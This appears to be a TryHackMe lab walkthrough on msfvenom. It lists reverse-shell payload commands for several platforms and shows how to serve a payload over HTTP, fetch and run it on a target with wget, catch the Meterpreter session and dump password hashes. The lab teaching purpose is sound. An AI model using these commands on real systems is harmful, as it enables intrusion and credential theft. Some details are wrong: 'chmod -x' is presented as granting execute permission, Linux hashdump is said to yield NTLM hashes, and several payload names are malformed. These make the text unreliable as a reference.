## msfVenom and reverse shell concepts
<ul>
  <li>Msfvenom – allows users to generate payloads to be used for exploits</li>
  <ul>
    <li>Various formats (PHP, exe, elf, dll, etc)</li>
    <li>Various target systems (Windows, Linux, Android, etc)</li>
  </ul>
  <li>Reverse shell – executed on a target machine, which sends back a connection to LHOST and LPORT (the listening (attacking / local) machine)</li>
  <ul>
    <li>Allows for communication back to attack machine</li>
  </ul>
</ul>
<br>
<h2>TryHackMe Room details</h2>
Target machine – Linux (64-bit) system
<br>
<h2>Section A: On target machine</h2>
<ol>
  <li>Run <code>sudo su </code> (to gain root privileges) (this is a pre-defined step for the room, not always guaranteed you will easily gain root on target)</li>
  <li>Enter provided user credentials (pre-defined for room)</li>
  <li>Use <code>uname -a</code> or <code>cat /etc/os-release</code> to confirm target system architecture </li>
  <ul>
    <li>64-bit target (looks like x86_x64) → x64 (preferred) OR x86 payload</li>
    <li>32-bit target (looks like i686) → ONLY x86 payload</li>
  </ul>
</ol>
<h2>Section B: On AttackBox</h2>
<ol>
<li>Create a reverse TCP shell payload for the target machine. <br>
<code>msfvenom -p linux/arch/Meterpreter/reverse_tcp LHOST=attackerIP LPORT=attackerListeningPort -f filetype > nameOfPayloadFile.extension</code></li>
&ensp; <i>** linux/x64/Meterpreter/reverse_tcp is what we use in this room, there are various payloads available for different OS versions,etc.</i>
<br/>
Few common payload formats: 
  <ul>
    <li>Linux Executable and Linkable Format (elf)</li>
      <code>msfvenom -p linux/x86/Meterpreter/reverse_tcp LHOST=10.10.X.X LPORT=XXXX -f elf > rev_shell.elf</code>
    <li>Windows</li>
      <code>msfvenom -p windows/Meterpreter/reverse_tcp LHOST=10.10.X.X LPORT=XXXX -f exe > rev_shell.exe</code>
    <li>PHP</li>
      <code>msfvenom -p php/Meterpreter_reverse_tcp LHOST=10.10.X.X LPORT=XXXX -f raw > rev_shell.php</code>
    <li>ASP</li>
      <code>msfvenom -p windows/Meterpreter/reverse_tcp LHOST=10.10.X.X LPORT=XXXX -f asp > rev_shell.asp</code>
    <li>Python</li>
      <code>msfvenom -p cmd/unix/reverse_python LHOST=10.10.X.X LPORT=XXXX -f raw > rev_shell.py</code>
    </ul>
    
<li>Use the exploit/multi/handler module</li>
<ol>
  <li>Used to handle Metasploit payloads, can be used for Meterpreter and regular shells</li>
</ol>
<li>Set parameters – LHOST, LPORT, payload</li>
<ol>
  <li>LHOST – Local Host (the IP of your AttackBox)</li>
  <li>LPORT – a port we can use to listen in </li>
  <li>Payload – the payload we had configured earlier (linux/x64/Meterpreter/reverse_tcp)</li>
</ol>
<li>Confirm information set using show options</li>
</ol>
<br/>
Now, we need to
<ol>
  <li>Get the reverse shell file to the target machine</li>
  <li>Run the shell with necessary (higher) permissions and Listen for that connection back on AttackBox</li>
  <li>Run post-exploit modules on target</li>
</ol>
<h2>Section C: Getting the reverse shell to the target machine</h2>
<ol>
  <li>On AttackBox: create a simple HTTP server on your attack machine, to be able to download the file</li>
  <ol>
    <li>Confirm If the payload file is created successfully using ls or relevant commands</li>
    <li>
      <code>python3 -m http.server 9000 </code>
    </li>
  </ol>
  <li>On Target: Use the wget command to download the file through this server</li>
  <ol>
    <li>
      <code>wget http://attack_machine_IP:serverPort/payloadfile.extension</code>
    </li>
  </ol>
  <li>You will notice the file's download process on the target</li>
  <li>Once the file is downloaded, confirm the file is present on target using ls or relevant commands</li>
</ol>

<h2>Section D: Run the reverse shell on Target</h2>
<ol>
  <li>On AttackBox:</li>
  <ol>
    <li>Begin the reverse_tcp exploit on the relevant module context</li>
  </ol>
  <li>On Target: </li>
  <ol>
    <li>Run <code>chmod -x payloadFile.extension</code> to allow executable permissions</li>
    <li>Execute the file using <code>./payloadFile.extension</code></li>
  </ol>
  <li>This will establish a Meterpreter connection on the target machine. A session creation message, and a session ID will be shown</li>

<h4>Problems faced at this step</h4>
  <p>If the session does not get created due to an issue with the payload: </p>
  <ul>
    <li>Check for payload parameters:</li>
    <ul>
      <li>Needs to have AttackBox’s IP and a port for the reverse connection</li>
      <li>Check for target systems architecture and create the payload accordingly</li>
      <li>Make sure the created payload has been set for your exploit (it usually has a default one set) using <code>set payload payloadModule</code></li>
    </ul>
    <li>Check payload type, extension, etc</li>
    <ul>
      <li>	PHP shells will have a different looking start and end tag (a comment in the middle of the start tag) – edit that file to remove the comment segment and save the file)</li>
      <li>Executable shells (.exe for Windows and. elf for Linux)</li>
    </ul>
    <li>Ensure LHOST and LPORT values are a match between payload and exploit parameters. LHOST will be the IP address of your attacking machine, and LPORT will be the port on which your handler will listen</li>
  </ul>
<li>On AttackBox: Use the <code>background</code> command to move the Meterpreter session to the background</li>
<ol>
  <li>Use <code>sessions</code> to view all active sessions of Meterpreter and their ID.</li>
</ol>
<li>Now, we use this session created to run a post-exploit module such as <b>post/linux/gather/hashdump</b> to dump all NTLM hashes of passwords of users</li>
<li>Use the relevant post exploit module, and set the Meterpreter session number</li>
<li>Run the exploit</li>
<br>
 <h4>Problems faced at this step:</h4>
 <p>If the post module throws an error such as “Post failed: ActiveRecord::RecordInvalid Validation failed: Session can't be blank”, check these: </p>
  <ul>
   <li>If Meterpreter session is active (can disconnect if target disconnects/ goes idle/ has a network issue)</li>
   <li>Set the right session ID to the post exploit module using <code>set SESSION sessionID</code>, and check if the parameters are set using <code>show options</code></li>
   <li>Check if the msf database is active and running</li>
     <ul>
       <li><code>db_status</code> (needs to be connected to msfconsole and running)</li>
       <li>Use <code>msfdb init</code> to initialize if it is not connected</li>
     </ul>
   <li>Upgrade the session to a Meterpreter session</li>
   <ul>
     <li>if the created Meterpreter session is not working as expected, it creates a new one or replaces the older one</li>
     <li>can be used to upgrade basic shells to a Meterpreter payload and connect it back to attackbox</li>
     <li><code>sessions -u sessionIndex</code></li>
   </ul>
   <li>Restart the msfconsole</li>
</ul>
</ol>

